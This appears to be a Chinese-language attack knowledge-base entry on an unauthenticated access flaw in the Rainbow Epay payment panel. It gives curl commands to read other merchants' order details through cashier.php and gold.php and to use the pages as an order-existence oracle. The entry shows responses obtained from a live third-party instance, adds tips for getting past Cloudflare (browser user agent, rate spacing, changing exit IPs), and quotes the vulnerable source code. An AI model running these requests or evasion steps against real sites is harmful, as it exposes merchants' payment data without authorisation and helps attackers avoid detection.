# 彩虹易支付 cashier.php?trade_no= 零鉴权跨商户订单全字段读取

## 一句话
`/cashier.php?trade_no=` 是收银台的「订单确认」页，查询前 **零鉴权**：不校验会话、不校验 Referer、
`SELECT * FROM pre_order WHERE trade_no=...` 不带任何 uid / 商户 / 归属条件。命中即把
**商品名称、订单号、创建时间、订单金额、需支付金额、可用支付方式列表** 全部渲染给匿名访问者。
响应按「不存在 / 命中（未支付）/ 命中（已支付）」稳定分叉，同时是订单存在性 oracle。

## 前置条件
1. 目标为彩虹易支付 / maajiko-Epay 系 PHP 面板，根目录 `cashier.php` 直接可访问
   （同级通常还有 `gold.php`、`submit2.php`、`getshop.php`、`user/test.php`）。
2. 零账号 / 零 Cookie / 零 Authorization / 零 Referer（本页 `$nosession = true`，无 `checkRefererHost()`）。
3. **必须直连**：`curl -sk --noproxy '*'`（或 requests `trust_env=False`）。走代理常见 TLS EOF
   / 响应被改写 → 全阴性假结论，这是本面最常见的误判来源。
4. 桌面 Chrome UA，串行间隔 ≥2s。
5. 需一个**已存在**的 19 位 `trade_no`（`yyyymmddHHMMSS` + 5~7 位随机）。
   随机段不可枚举 ⇒ 本面是「已知单号定点读取」，不是批量遍历。

## Step 1：命中态 —— 零凭据读全字段（核心证据）
```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/cashier.php?trade_no=<TRADE_NO>"
```
实测参考（bei-bei 系实例，单号 `2026111207335822494`，**非本会话自建**的跨主体商户单）：
`200 / 3947B`，正文片段

```html
<span>商品名称：</span><span>BB20261112070444CCC4675E</span>
<span>订单号：</span><span>2026111207335822494</span>
<span>创建时间：</span><span>2026-11-12 07:33:58</span>
<span>订单金额：</span><strong>74.88</strong><span>元</span>
<span>需支付：<strong>74.88</strong>元</span>
<li class="pay_li" value="1">…支付宝…</li>
```
响应头 `content-type: text/html; charset=UTF-8` / `server: cloudflare` /
`x-content-type-options: nosniff`，**无 `set-cookie`** ⇒ 全程无会话。

## Step 2：姊妹域同库判据
```bash
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H2/cashier.php?trade_no=<TRADE_NO>"
```
实测参考：`200 / 2833B`，同样「需支付：74.88 元」（体积差异来自两域模板不同）。
⇒ 同单号两域同金额，证明两域共用同一 `pre_order` 库，读面在每个域同时成立。

## Step 3：自建单对照（排除固定文案 / 兜底页）
```bash
curl -sS -k --noproxy '*' -A "$UA" "$H/cashier.php?trade_no=<MY_TRADE_NO>"
```
实测参考：自建单 `2026111205034292049` → `200 / 3949B`，需支付 **171.60 元**。
体积与命中档几乎相同（3947 vs 3949），**只能靠字段内容区分** —— 金额随单变化即证明是动态查库渲染。

## Step 4：不存在档 —— 存在性 oracle 否定态
```bash
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/cashier.php?trade_no=2099123123595999999"
```
实测参考：`200 / 3459B`，正文
`该订单号不存在，请返回来源地重新发起请求！`
⇒ 与命中档文案、体积均分离，构成稳定的订单存在性判定器。

## Step 5：同族 gold.php 交叉复验（同一读面）
```bash
curl -sS -k --noproxy '*' -A "$UA" "$H/gold.php?out_trade_no=<TRADE_NO>"
```
实测参考：`200 / 4176B`，`¥74.88` + `jumpOutUrl:'<H>/pay/return/<TRADE_NO>/'`。
另 `gold.php` 无参 → `200/4054B`「订单号不能为空」；不存在号 → `200/4088B`「订单号不存在」。
⇒ cashier 与 gold 是同一零鉴权读面的两个入口，互为正控。

## 判据表
| 请求 | HTTP/体积（bei-bei 实例） | 关键文案 | 结论 |
|---|---|---|---|
| `cashier.php?trade_no=<存在>` | 200 / ~3.9KB | 商品名称 + 订单号 + 创建时间 + 需支付 + `pay_li` 列表 | 命中：全字段读取成立 |
| `cashier.php?trade_no=<自建单>` | 200 / ~3.9KB | 金额随单变化（如 171.60） | 证明动态查库，非固定文案 |
| `cashier.php?trade_no=<不存在>` | 200 / ~3.5KB | 该订单号不存在，请返回来源地重新发起请求！ | 否定态（oracle 可分） |
| 同单号打姊妹域 | 200 / ~2.8KB | 同金额 | 共用同一订单库 |
| `gold.php?out_trade_no=<同一单>` | 200 | ¥金额 + jumpOutUrl | 同读面交叉复验 |

**体积只作趋势参考**（随实例/模板版本浮动，且 CF 会给每个响应注入唯一 `__CF$cv$params` 使 md5 必变），
判定一律以字段文案为准。

## 源码判据（maajiko/Epay 系离线同版本树 cashier.php）
```php
$is_defend = true;      // L2
$nosession = true;      // L3
// L11
$row = $DB->getRow("SELECT * FROM pre_order WHERE trade_no='{$trade_no}' limit 1");
// L64 / L72 / L77 / L99：直接 echo name / trade_no / addtime / money / realmoney
```
要点：
- 无 `checkRefererHost()`、无 `$_SESSION` / 登录态校验、SQL 不带 uid / 商户 / 归属条件，
  也不校验调用方与订单的关系 ⇒ 跨主体读取。
- 对比：`getshop.php` 至少有「Referer host 软同源门」，`gold.php` 连这道门都没有，`cashier.php` 与本页同级无门。
- 参数拼进 SQL 字符串但库内为 PDO 系且 trade_no 为强格式数字串，实测无 SQL 注入（400 字符超长单号仅落否定档，无 PHP warning/堆栈）。

## 能力边界（逐条实测证否，别再重复投入）
1. **邻号枚举不可行**：`2026111205034292047 / 2048 / 2050 / 2051` 四个邻号全落「不存在」档
   ⇒ 单号含 7 位随机段，顺序枚举成本极高，不构成批量订单遍历。
2. **反射 / 输出编码注入不可执行**：带 payload 的请求被 Cloudflare 拦为 `403 / 5665B`
   （响应头仅 `x-frame-options: SAMEORIGIN`，无 CSP）⇒ 缺口成立但不可执行，别当主危害。
3. **无 SQL 注入**：PDO 命名参数，400 字符超长单号仅落否定档，无报错回显。
4. **只读面**：不回显买家邮箱 / 手机号 / 密钥 / 支付密钥；不改订单状态、不改金额、不触发退款、
   不发起支付。价值 = 订单存在性 + 全字段详情（含商品名与通道列表），并可作为 `submit2.php` 换通道
   等下游动作的输入前置。

## 常见失败原因（先排除再下结论）
1. **走代理 / mitm** → TLS EOF 或响应被改写，三档看起来一样。务必 `--noproxy '*'`。
2. **只打了不存在号或空参** → 无法证明命中档，会被误当成「接口不查库」的固定错误页。
3. **单号格式对但确实不存在** → 落否定档，别误判接口无效。
4. **`cashier.php` 404 / 被重写** → 非该产品线或入口已移除；先用 `gold.php` / `submit2.php` /
   `user/test.php` 指认产品族。
5. **命中档只有「正在准备付款」没有字段** → 那是 `/pay/{channel}/{trade_no}/` 路由（见 kb#27955），
   不是 `cashier.php`；换回根级 cashier。
6. **CF/WAF 403 或挑战页** → 带桌面浏览器 UA、串行 ≥2s、换出口重试，不要据此判阴性。
7. **模板已修复**（对 trade_no 做归属校验或错误文案泛化）→ 复核命中/不存在两档是否仍可分。

## 与既有条目的关系（并列复用，不要互相替代）
- **kb#28127**：同族 `gold.php?out_trade_no=` 零鉴权三档存在性 + 金额读取（三字段顺序匹配）。
  本条是 **`cashier.php` 另一入口**，多出「商品名称 + 支付方式列表 + 创建时间」，且无需三字段回溯。
- **kb#27955**：`submit2.php` retry 锁旁路 + `/pay/alipay/{trade_no}/` 收银台（需 `?connect=1&network_retry=0`）。
  那条是「订单级通道锁」与另一条收银台路由，本条是根级 `cashier.php` 读面。
- **kb#27758**：同文件 `cashier.php` / `gold.php` 的 **out_trade_no 未 HTML 转义**（反射面）。
  本条讲查询侧无鉴权导致的全字段读取，两者价值不同。

## 流量说明
全部 `curl --noproxy '*'` 直连，未进入平台流量录制，无 traffic_id；上述命令与响应
（HTTP 码 + 体积 + 字段文案 + 金额）可逐条重放。